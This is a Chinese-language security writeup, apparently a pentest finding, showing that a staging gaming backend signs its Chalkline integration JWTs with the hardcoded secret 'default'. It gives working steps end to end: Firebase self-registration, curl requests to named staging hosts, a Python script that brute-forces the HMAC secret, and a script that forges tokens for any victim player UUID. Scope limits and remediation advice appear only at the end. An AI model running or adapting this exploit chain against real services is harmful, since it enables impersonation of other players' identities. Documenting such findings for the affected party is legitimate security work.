# Scion/PeakPlay staging Chalkline 集成令牌 HS256 硬编码密钥 "default"

## 0. 适用面与前置
- 目标形态：Scion/PeakPlay 系玩家后端（Fastify），第三方游戏平台 Chalkline 的集成令牌由
  `POST /player/integration/chalkline/token` 在服务端签发。
- 必需请求头：`Site-Domain: player-portal.staging.<主域>`（staging 白名单；错值 403/404）。
- 前置账号：自注册低权限玩家即可。路径：
  1. `GET /player/session/authconfig?userType=player` 取 Firebase web apiKey；
  2. `POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<API_KEY>`
     `{"email":"<self>@example.com","password":"<StrongPass123!>","returnSecureToken":true}`；
  3. `POST /player/session/open`
     `{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player"}`
     → 200 `{"sessionToken":"eyJ..."}`（这就是 Bearer）。
- 本地只需 Python3 标准库（hmac/hashlib/base64/json）。

## 1. 取一份真实 Chalkline token（仅作离线比对样本）
```bash
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
BASE='https://api.staging.rubyscion.tech'
SD='player-portal.staging.rubyscion.tech'

curl -s --noproxy '*' -A "$UA" \
  -H "Site-Domain: $SD" \
  -H "Authorization: Bearer <自建玩家 sessionToken>" \
  -H 'Content-Type: application/json' \
  -X POST -d '{"slug":"x"}' \
  "$BASE/player/integration/chalkline/token"
# → 200 {"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."}
```
payload 结构：`{"sub":"<玩家UUID>","slug":"x","currency":"GOLD_COINS","exp":<float>,"maxExpiry":<float>,"iat":<float>}`，
header：`{"alg":"HS256","typ":"JWT"}`。

判据补充：
- 不带 Authorization → 401 `{"message":"missing authorization header","code":"401"}`；
- body 缺 slug → 400 `{"message":"body must have required property 'slug'","code":"FST_ERR_VALIDATION"}`；
  说明路由在校验完鉴权/参数后正常进入签发逻辑。

## 2. 离线坐实密钥 "default"
```python
# crack_chalk.py
import hmac, hashlib, base64, sys, os

tok = open('chalkline_token.txt').read().strip()
h, p, sig = tok.split('.')
sigb = base64.urlsafe_b64decode(sig + '=' * (-len(sig) % 4))
msg = f'{h}.{p}'.encode()

def test(secret):
    k = secret.encode() if isinstance(secret, str) else secret
    return hmac.compare_digest(hmac.new(k, msg, hashlib.sha256).digest(), sigb)

cands = set(['default', 'secret', 'jwt', 'jwtsecret', 'changeme', 'supersecret', 'password', 'admin',
             'chalkline', 'Chalkline', 'chalkline-secret', 'chalkline_secret', 'chalklineSecret',
             'chalkline123', 'chalkline2024', 'chalkline2025', 'chalkline2026',
             'rubyscion', 'scion', 'peakplay', 'staging', 'staging-secret', 'dev', 'test',
             'integration', 'integration-secret', 'gold', 'GOLD_COINS'])
for b in list(cands):
    for s in ['', '1', '12', '123', '1234', '!', '2024', '2025', '_secret', '-secret']:
        cands.add(b + s)
for fn in ['/usr/share/dict/words']:
    try:
        for w in open(fn, errors='ignore'):
            w = w.strip()
            if w and len(w) <= 64:
                cands.add(w); cands.add(w.lower()); cands.add(w.capitalize())
    except Exception:
        pass

for c in cands:
    if test(c):
        print('MATCH:', repr(c))
        break
else:
    print('NO MATCH — 扩字典：brand/环境名 + 数字后缀，别急着否定')
```
本目标命中：`MATCH: 'default'`。关键复核：**两次独立签发**的 token 都要能复算一致，避免偶然/同签名段误判。

## 3. 伪造任意玩家 sub
```python
# forge_chalkline.py
import json, time, hmac, hashlib, base64

SECRET = b'default'
VICTIM = '<目标玩家UUID>'
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()

def mint(payload):
    h = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(',', ':')).encode())
    p = b64(json.dumps(payload, separators=(',', ':')).encode())
    sig = b64(hmac.new(SECRET, f'{h}.{p}'.encode(), hashlib.sha256).digest())
    return f'{h}.{p}.{sig}'

now = int(time.time())
tok = mint({
    "sub": VICTIM,
    "slug": "x",
    "currency": "GOLD_COINS",
    "exp": now + 3600,
    "maxExpiry": now + 3600 * 6,
    "iat": now,
})
print(tok)
```
实测输出可正常 `verify=True`，且 sub 已换成目标 UUID。

## 4. 判据与边界
- **成立判据**：真实样本的 header.payload 用 secret="default" 计算 HMAC-SHA256，与第三段 base64url 解码值逐字节一致（两次独立签发均成立）。
  这是"密钥就是 default"的直接证据，不依赖任何猜测性弱口令字典。
- **影响范围**：可离线伪造 sub=任意玩家 UUID 的 Chalkline 令牌 = 第三方游戏平台上的玩家身份伪造原语。
- **必须标注的边界**：
  1. 生产同端点实测 500 `{"message":"Generate Chalkline Token Failed","code":"UNKNOWN_ERROR"}`，
     Chalkline 未启用 → 当前只影响 staging；
  2. Chalkline 服务端（第三方域名）是否接受该伪造令牌**未验证**（不在授权范围），
     不要把"可伪造"直接升级成"已接管第三方账号"；
  3. 该令牌不是本平台的 sessionToken，不能用于访问 `/player/*` 业务接口。
     若目标是接管本站玩家，走 sessionToken 那条链（见关联条目）。

## 5. 失败时的常见原因
1. `Site-Domain` 头缺失/值不对 → 403/404（Fastify 404 信封），先做基线，不是签名问题。
2. 自建账号未完成 Firebase 建号/session open → Bearer 无效，接口 401。
3. 忘了 body 里的 `slug` → 400 FST_ERR_VALIDATION。
4. 复算不匹配：先确认 token 未过期、header.payload 未做任何重编码（原样按 `.` 切分），
   再扩候选；`default` 这类极短值一定放进首批候选。
5. 生产环境 500 属预期（未启用），不要误判为密钥错误。

## 6. 修复建议
- Chalkline 集成令牌改用高熵随机密钥，按环境隔离，禁止 `default`/产品名等可猜值；
- 集成令牌加入 `aud/iss`（Chalkline 侧校验），并缩短 exp；
- 未启用的集成在代码层直接禁用，不要保留可签发的默认密钥路径。
